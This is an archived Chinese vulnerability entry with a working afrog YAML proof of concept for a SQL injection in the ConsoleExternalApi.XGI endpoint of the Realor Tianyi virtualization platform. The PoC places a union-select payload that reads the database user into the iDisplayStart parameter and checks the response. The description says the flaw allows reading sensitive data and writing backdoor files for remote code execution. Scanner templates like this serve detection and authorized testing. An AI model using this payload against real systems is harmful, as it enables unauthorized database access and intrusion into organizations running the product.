---
title: 'realor-console-external-api-xgi-sqli: 瑞友天翼虚拟化平台ConsoleExternalApi.XGI接口SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 瑞友天翼
product: 瑞友天翼虚拟化平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/realor-console-external-api-xgi-sqli.yaml
biupoc_url: https://poc.biu.life/ti/otte0z5uH4wcat4UBTyxASLQqjE7gaQD-hzz1dTiH3WyiSNwbNCZtRVaHPheaDivBB-g27IDUWuf7OHAjuxsBdp_RWDa8OfXg_owskb01c1r3ww9ki5Ns-XVzwnPLTGg0q3uqjY34ICB9KIK9kUvdw0Zl6Wir0n3aQ
references:
- https://0xf4n9x.github.io/realor-tianyi-multiple-sqli2rce.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%91%9E%E5%8F%8B%E5%A4%A9%E7%BF%BC%E5%BA%94%E7%94%A8%E8%99%9A%E6%8B%9F%E5%8C%96%E7%B3%BB%E7%BB%9F-AgentBoard.XGI-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hetianlab/p/hetianlab.html
- https://www.ch35tnut.com/zh-cn/vulnerability/%E7%91%9E%E5%8F%8B%E5%A4%A9%E7%BF%BC-rce/
- https://github.com/hkxueqi/realor-sql-Injection-exp
- https://cn-sec.com/archives/2741760.html
- https://www.ddpoc.com/DVB-2023-4583.html
- https://www.cnblogs.com/hetianlab/p/18281128
- https://blog.csdn.net/mashiro_hibiki/article/details/138679688
- https://www.h3c.com/cn/d_202305/1844486_30003_0.htm
---

# realor-console-external-api-xgi-sqli: 瑞友天翼虚拟化平台ConsoleExternalApi.XGI接口SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/otte0z5uH4wcat4UBTyxASLQqjE7gaQD-hzz1dTiH3WyiSNwbNCZtRVaHPheaDivBB-g27IDUWuf7OHAjuxsBdp_RWDa8OfXg_owskb01c1r3ww9ki5Ns-XVzwnPLTGg0q3uqjY34ICB9KIK9kUvdw0Zl6Wir0n3aQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：瑞友天翼虚拟化平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

天翼虚拟化平台ConsoleExternalApi.XGI接口存在SQL注入，攻击者可获取数据库敏感信息，写入后门文件实现rce。

## PoC

```yaml
id: realor-console-external-api-xgi-sqli

info:
  name: 瑞友天翼虚拟化平台ConsoleExternalApi.XGI接口SQL注入
  author: clearx
  severity: high
  verified: true
  description: |-
    天翼虚拟化平台ConsoleExternalApi.XGI接口存在SQL注入，攻击者可获取数据库敏感信息，写入后门文件实现rce。
  reference:
    - https://mp.weixin.qq.com/s/XFEqd3YdeQGY9Si08Rv1yg
    - https://mp.weixin.qq.com/s/vGzEkgiEx-4Ojrhm5REtfQ
  tags: realor,sqli,rce
  created: 2025/3/28

set:
  sqlinject-poc: "1+union+select+1,2,3,4,5,user()%23"

rules:
  r0:
    request:
      method: GET
      path: /ConsoleExternalApi.XGI?key=inner&initParams=command_getAppVisitLogByDataTable__user_admin__pwd_xxx__serverIdStr_1&sign=0a3d5f4f69628f32217ea9704d12bd6d&iDisplayStart={{sqlinject-poc}}
    expression: response.status == 200 &&
      response.body.bcontains(b'iTotalRecords') &&
      response.body.bcontains(b'iTotalDisplayRecords')

expression: r0()
```

独立文件：[`pocs/2025/2025_realor-console-external-api-xgi-sqli-瑞友天翼虚拟化平台consoleexternalapi-xgi接口sql注入.yaml`](../../pocs/2025/2025_realor-console-external-api-xgi-sqli-瑞友天翼虚拟化平台consoleexternalapi-xgi接口sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/realor-console-external-api-xgi-sqli.yaml
- https://0xf4n9x.github.io/realor-tianyi-multiple-sqli2rce.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%91%9E%E5%8F%8B%E5%A4%A9%E7%BF%BC%E5%BA%94%E7%94%A8%E8%99%9A%E6%8B%9F%E5%8C%96%E7%B3%BB%E7%BB%9F-AgentBoard.XGI-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hetianlab/p/hetianlab.html
- https://www.ch35tnut.com/zh-cn/vulnerability/%E7%91%9E%E5%8F%8B%E5%A4%A9%E7%BF%BC-rce/
- https://github.com/hkxueqi/realor-sql-Injection-exp
- https://cn-sec.com/archives/2741760.html
- https://www.ddpoc.com/DVB-2023-4583.html
- https://www.cnblogs.com/hetianlab/p/18281128
- https://blog.csdn.net/mashiro_hibiki/article/details/138679688
- https://www.h3c.com/cn/d_202305/1844486_30003_0.htm
